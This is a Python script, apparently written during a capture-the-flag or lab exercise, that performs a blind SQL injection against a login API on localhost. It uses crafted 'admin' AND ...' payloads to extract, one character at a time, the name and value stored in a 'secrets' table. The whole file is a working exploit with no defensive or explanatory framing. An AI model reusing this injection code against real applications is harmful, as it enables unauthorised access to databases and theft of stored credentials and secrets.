import urllib.request
import urllib.parse
import string

def test_user(payload):
    url = "http://127.0.0.1:26787/api/login?user=" + urllib.parse.quote(payload) + "&name=test"
    try:
        with urllib.request.urlopen(url, timeout=5) as r:
            data = r.read().decode()
            return data
    except:
        return None

def is_true(payload):
    r = test_user(payload)
    if r is None:
        return False
    return "' AND" not in r and "' OR" not in r

# Extract actual data from 'secrets' table - the query was wrong, fix it
# Table: secrets (columns: name, value)
print("=== Extracting data from 'secrets' table ===")

# First, let's extract the 'name' column value from row 0
print("\n--- Value of 'name' column ---")
# Get length
for length in range(1, 100):
    payload = f"admin' AND (SELECT length(name) FROM secrets LIMIT 1 OFFSET 0)={length}--"
    if is_true(payload):
        print(f"  name length: {length}")
        # Extract name
        name_val = ""
        for pos in range(1, length + 1):
            for c in string.ascii_lowercase + string.ascii_uppercase + string.digits + "_-{} !@#$%^&*()+=[]|:;<>,.?/~`":
                payload = f"admin' AND unicode(substr((SELECT name FROM secrets LIMIT 1 OFFSET 0),{pos},1))={ord(c)}--"
                if is_true(payload):
                    name_val += c
                    break
            else:
                name_val += "?"
        print(f"  name = '{name_val}'")
        break

# Now extract the 'value' column from row 0
print(f"\n--- Value of 'value' column ---")
for length in range(1, 200):
    payload = f"admin' AND (SELECT length(value) FROM secrets LIMIT 1 OFFSET 0)={length}--"
    if is_true(payload):
        print(f"  value length: {length}")
        val = ""
        for pos in range(1, length + 1):
            found = False
            for c in string.printable:
                if c in "'\"\\\n\r\t\x0b\x0c":
                    continue
                payload = f"admin' AND unicode(substr((SELECT value FROM secrets LIMIT 1 OFFSET 0),{pos},1))={ord(c)}--"
                if is_true(payload):
                    val += c
                    found = True
                    break
            if not found:
                val += "?"
        print(f"  value = '{val}'")
        break

print("\nDone")

